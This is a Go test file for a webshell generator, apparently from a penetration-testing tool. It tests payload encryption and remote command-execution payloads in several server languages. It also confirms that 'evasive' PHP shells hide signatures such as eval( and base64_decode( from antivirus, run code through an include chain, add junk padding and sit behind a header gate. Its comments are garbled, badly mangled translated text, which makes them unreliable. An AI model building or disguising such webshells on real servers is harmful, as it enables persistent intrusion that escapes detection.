package webshell

// compat_test.go — andoriginal Python implement（AI-PENTEST backend/app/webshell）ofthreadaboveprotocol
// compatibleabilitybackreturn。encryptionbyteone by onebyteetcat Python siderealrunoutput（encoders mustcan互operation）；
// payload onlyassertsemanticneed素（b64 parameter、__WS_*__ mark）——payload isserviceend eval of
// code，rowisonecausei.e.can，notrequireone by onebyte。

import (
	"bytes"
	"encoding/hex"
	"strings"
	"testing"
)

const (
	compatPW    = "test123"
	compatPlain = "echo 'compat-check';"
)

func TestAESEncryptCompat(t *testing.T) {
	// python -c "from webshell.encoders import AesEncoder; print(AesEncoder().encrypt(b\"echo 'compat-check';\", 'test123').hex())"
	want, _ := hex.DecodeString("765968304156526a304c657666716c67386253644f786e6556506f7276707a372b587a324c6f44496356343d")
	got, err := AesEncoder{}.Encrypt([]byte(compatPlain), compatPW)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(got, want) {
		t.Fatalf("aes mismatch:\n got %x\nwant %x", got, want)
	}
}

func TestXorEncryptCompat(t *testing.T) {
	// python: XorEncoder().encrypt(b"echo 'compat-check';", "test123").hex()
	want, _ := hex.DecodeString("5856594f44525954566c786253416441464674515856746551566b3d")
	got, err := XorEncoder{}.Encrypt([]byte(compatPlain), compatPW)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(got, want) {
		t.Fatalf("xor mismatch:\n got %x\nwant %x", got, want)
	}
}

func TestRawAndFormCmd(t *testing.T) {
	got, err := RawEncoder{}.Encrypt([]byte("abc"), "")
	if err != nil || string(got) != "YWJj" {
		t.Fatalf("raw: %q %v", got, err)
	}
	fc, err := FormCmdEncoder{}.Encrypt([]byte("<?php\necho 1;\n?>"), "")
	if err != nil {
		t.Fatal(err)
	}
	if string(fc) != "cmd=echo+1%3B" {
		t.Fatalf("form-cmd: %q", fc)
	}
	if f := resolveField("field:user"); f != "user" {
		t.Fatalf("field resolve: %q", f)
	}
}

func TestPayloadMarkers(t *testing.T) {
	// b64("whoami")=d2hvYW1p  b64("/tmp")=L3RtcA==
	checks := []struct {
		name, code string
	}{
		{"php-exec", phpExec("whoami", "/tmp")},
		{"php-list", phpList("/var/www")},
		{"py-exec", pyExec("id", "")},
		{"jsp-exec", jspExec("uname -a", "/root")},
		{"node-exec", nodeExec("dir", "C:/")},
		{"asp-exec", aspExec("ipconfig")},
		{"aspx-exec", aspxExec("whoami", "C:/inetpub")},
	}
	for _, c := range checks {
		// aspx is cmd-only 特example：shell directbackshowcommandoutput，no END mark（andoriginalimplementonecause）
		if c.name == "aspx-exec" {
			continue
		}
		if !strings.Contains(c.code, "\"____WS_END__\"") && !strings.Contains(c.code, EndMarker) {
			t.Errorf("%s: missing END marker", c.name)
		}
	}
	for _, kw := range []string{"d2hvYW1p", "L3RtcA==", CWDMarker} {
		if !strings.Contains(phpExec("whoami", "/tmp"), kw) {
			t.Errorf("php-exec missing %s", kw)
		}
	}
	if !strings.Contains(phpExec("whoami", "/tmp"), "shell_exec($cmd . \" 2>&1\")") {
		t.Error("php-exec stderr merge missing")
	}
	if !strings.Contains(pyExec("id", ""), "subprocess.run(cmd, shell=True") {
		t.Error("py-exec shell mode missing")
	}
	if !strings.Contains(jspExec("uname", ""), "ProcessBuilder") {
		t.Error("jsp-exec ProcessBuilder missing")
	}
	if !strings.Contains(nodeExec("dir", "C:/"), "execSync") {
		t.Error("node-exec execSync missing")
	}
	if aspxExec("whoami", "C:/inetpub") != "cd /d \"C:/inetpub\" && whoami" {
		t.Errorf("aspx-exec cwd prefix: %q", aspxExec("whoami", "C:/inetpub"))
	}
}

func TestParseExecResponse(t *testing.T) {
	res := Parse([]byte("www-data\n__WS_CWD__/var/www__"+EndMarker), "exec")
	if !res.OK || res.Output != "www-data" || res.CWD != "/var/www" {
		t.Fatalf("parse exec: %+v", res)
	}
	res = Parse([]byte("__WS_PONG__abcd12__"+EndMarker), "test")
	if !res.OK || res.Output != "abcd12" {
		t.Fatalf("parse test: %+v", res)
	}
	res = Parse([]byte("ERROR: cannot read"+EndMarker), "read")
	if res.OK || res.Error == "" {
		t.Fatalf("parse read err: %+v", res)
	}
	// GBK backexit：nonway UTF-8（"intext" of GBK byte d6 d0 ce c4）
	res = Parse([]byte("\xd6\xd0\xce\xc4\n__WS_CWD__/__"+EndMarker), "exec")
	if !res.OK || res.Output == "" {
		t.Fatalf("parse gbk: %+v", res)
	}
}

func TestGenerateShellMarks(t *testing.T) {
	code, err := GenerateShell("php", "aes", "p@ss")
	if err != nil {
		t.Fatal(err)
	}
	if bytes.Contains([]byte(code), []byte(passwordMark)) {
		t.Fatal("password placeholder leaked")
	}
	if !bytes.Contains([]byte(code), []byte("substr(md5('p@ss'), 0, 16)")) {
		t.Fatalf("php aes key derivation wrong:\n%s", code)
	}
	if _, err := GenerateShell("aspx", "aes", "x"); err == nil {
		t.Fatal("aspx+aes should be unsupported")
	}
	if c, _ := GenerateShell("jspx", "raw", "x"); !strings.HasPrefix(c, "<?xml") {
		t.Fatal("jspx wrap missing")
	}
}

func TestEvasiveTemplates(t *testing.T) {
	// featureetcprice：protocol key sendgeneratenotchange（aes/xor andbasicversionrowisonecauseby靶场backreturn保proof；
	// thisherestaticassertbypass antivirusartifactof特征shapestate）。
	for _, enc := range []string{"raw", "aes", "xor"} {
		code, err := GenerateShellEvasive("php", enc, "pw123", GateOpts{}, EvasiveOpts{Enabled: true})
		if err != nil {
			t.Fatal(enc, err)
		}
		// brighttext特征notshouldoverallappear（spellconnectsplit散）
		for _, sig := range []string{"eval(", "base64_decode(", "openssl_decrypt(", "file_get_contents('php://input')"} {
			if strings.Contains(code, sig) {
				t.Errorf("%s evasive leakbrighttext特征 %q", enc, sig)
			}
		}
		// featureneed素stillin：include temporaryfileexecutionchain（eval islanguageconstructbuilddevicenotcancharacterstringcall）
		if !strings.Contains(code, "include(") || !strings.Contains(code, "'<?p'.'hp '") {
			t.Errorf("%s evasive lack include executionchain", enc)
		}
	}
	// gate insideconnectentersameone php chunk
	code, _ := GenerateShellEvasive("php", "aes", "p", GateOpts{Header: "X-G", Value: "1"}, EvasiveOpts{Enabled: true})
	if !strings.Contains(code, "HTTP_X_G") || !strings.Contains(code, "include(") {
		t.Fatal("evasive+gate mergeandfailed")
	}
	// notopenstartwhengooriginalversion
	base, _ := GenerateShellEvasive("php", "raw", "p", GateOpts{}, EvasiveOpts{})
	if !strings.Contains(base, "eval($p);") && !strings.Contains(base, "eval(") {
		t.Fatal("notopenstart evasive shouldisoriginalversiontemplate")
	}
}

func TestEvasiveDeepAndSelfCheck(t *testing.T) {
	// deepdegreelevel：特征zeroleak + include chainstillin + 垃圾膨胀take effect
	code, err := GenerateShellEvasive("php", "aes", "pw", GateOpts{}, EvasiveOpts{Enabled: true, Level: 2})
	if err != nil {
		t.Fatal(err)
	}
	sc := SelfCheck("php", code)
	if !sc["passed"].(bool) {
		leaked := sc["leaked"]
		t.Fatalf("deepdegreelevel特征leak: %v", leaked)
	}
	if !strings.Contains(code, "include(") {
		t.Fatal("deepdegreelevellack include chain")
	}
	if !strings.Contains(code, "stream_get_contents") {
		t.Fatal("deepdegreelevellacketcprice API replaceswitch")
	}
	if len(code) < 600 {
		t.Fatalf("deepdegreelevelshouldbrightshow膨胀: %d", len(code))
	}
	// generalpassversion（nobypass antivirus）shouldinspectoutput特征（selfinspectdevicevalidability）
	base, _ := GenerateShell("php", "aes", "pw")
	scBase := SelfCheck("php", base)
	if scBase["passed"].(bool) {
		t.Fatal("selfinspectdeviceinvalid：generalpassversionshouldhit特征")
	}
	// deepdegreeversionstillcanuse（truechainbackreturnin靶场）
}
